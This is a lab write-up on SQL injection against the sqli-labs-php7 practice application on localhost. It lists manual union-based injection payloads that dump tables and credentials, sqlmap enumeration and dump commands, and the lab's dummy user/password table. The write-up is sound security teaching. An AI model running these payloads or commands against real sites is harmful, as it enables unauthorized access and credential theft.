# SQL Injection Lab

The purpose of this lab was to understand and demonstrate SQL injection vulnerabilities through both manual exploitation techniques and automated tools (sqlmap). The target application was sqli-labs-php7 running locally on port 8090.

---

## Part 1: Manual SQL Injection

### 1 Display Login Name and Password for Arbitrary User

**Payload:**
```
http://127.0.0.1:8090/Less-1?id=1' OR 1=1 --+
```

**Explanation:** The `OR 1=1` condition always evaluates to true, causing the query to return all users. The single quote breaks out of the string context, and `--+` comments out the remainder of the original query.

---

### 2 Error Condition - Exceeding Number of Columns

**Working Query (3 columns):**
```
http://127.0.0.1:8090/Less-1?id=1' ORDER BY 3 --+
```

**Error Query (4 columns - exceeds available):**
```
http://127.0.0.1:8090/Less-1?id=1' ORDER BY 4 --+
```

**Explanation:** The `ORDER BY` clause is used to determine the number of columns in the query. When we exceed the actual number of columns (3), MySQL throws an error indicating the column doesn't exist.

---

### 3 Union Select with Custom Values

**Payload:**
```
http://127.0.0.1:8090/Less-1?id=-1' UNION SELECT 1,'MyLoginName','MyPassword' --+
```

**Explanation:** The `-1` ensures the original query returns no results, allowing our UNION SELECT values to display. We inject custom strings into the login name and password display fields.

---

### 4 Union Select - MySQL User and Database

**Payload:**
```
http://127.0.0.1:8090/Less-1?id=-1' UNION SELECT 1,user(),database() --+
```

**Explanation:** MySQL built-in functions `user()` and `database()` reveal the current database user and database name, providing valuable information for further exploitation.

**Expected Output:**
- User: `root@localhost`
- Database: `security`

---

### 5 Union Select - Dump All Tables

**Payload:**
```
http://127.0.0.1:8090/Less-1?id=-1' UNION SELECT 1,2,group_concat(table_name) FROM information_schema.tables WHERE table_schema=database() --+
```

**Explanation:** The `information_schema.tables` is a MySQL metadata table containing information about all tables. We use `group_concat()` to combine all table names into a single string output.

**Expected Output:** `emails,referers,uagents,users`

---

### 6 Union Select - Dump Usernames and Passwords

**Payload:**
```
http://127.0.0.1:8090/Less-1?id=-1' UNION SELECT 1,group_concat(username),group_concat(password) FROM users --+
```

**Alternative (Combined Output):**
```
http://127.0.0.1:8090/Less-1?id=-1' UNION SELECT 1,2,group_concat(username,0x3a,password) FROM users --+
```

**Explanation:** Direct extraction of credentials from the users table. The `0x3a` is hexadecimal for a colon (`:`) used as a separator between username and password pairs.


---

## Part 2: Automated Exploitation with sqlmap

### 1 Initial Scan (Medium Difficulty)

**Command:**
```bash
sqlmap -u "http://127.0.0.1:8090/Less-1?id=1" --level=3 --risk=2
```

**Parameters:**
| Flag | Value | Description |
|------|-------|-------------|
| `-u` | URL | Target URL with injectable parameter |
| `--level` | 3 | Medium testing intensity (1-5) |
| `--risk` | 2 | Medium risk level (1-3) |

---

### 2 Intermediate Enumeration

**List Databases:**
```bash
sqlmap -u "http://127.0.0.1:8090/Less-1?id=1" --level=3 --risk=2 --dbs
```

**List Tables in Security Database:**
```bash
sqlmap -u "http://127.0.0.1:8090/Less-1?id=1" --level=3 --risk=2 -D security --tables
```

**List Columns in Users Table:**
```bash
sqlmap -u "http://127.0.0.1:8090/Less-1?id=1" --level=3 --risk=2 -D security -T users --columns
```

---

### 3 Dump Users Table

**Command:**
```bash
sqlmap -u "http://127.0.0.1:8090/Less-1?id=1" --level=3 --risk=2 -D security -T users --dump
```

**One-Liner (Skip Prompts):**
```bash
sqlmap -u "http://127.0.0.1:8090/Less-1?id=1" --level=3 --risk=2 -D security -T users --dump --batch
```

**Output Location:** `~/.local/share/sqlmap/output/127.0.0.1/dump/security/users.csv`

**Screenshot:**  
![sqlmap Users Dump](screenshots/sqlmap-users-dump.png)

---

## Results

### Extracted Credentials

| ID | Username | Password |
|----|----------|----------|
| 1 | Dumb | Dumb |
| 2 | Angelina | I-kill-you |
| 3 | Dummy | p@ssword |
| 4 | secure | crappy |
| 5 | stupid | stupidity |
| 6 | superman | genious |
| 7 | batman | mob!telecom |
| 8 | admin | admin |
| 9 | admin1 | admin1 |
| 10 | admin2 | admin2 |
| 11 | admin3 | admin3 |
| 12 | dhakkan | dumbo |
| 13 | admin4 | admin4 |

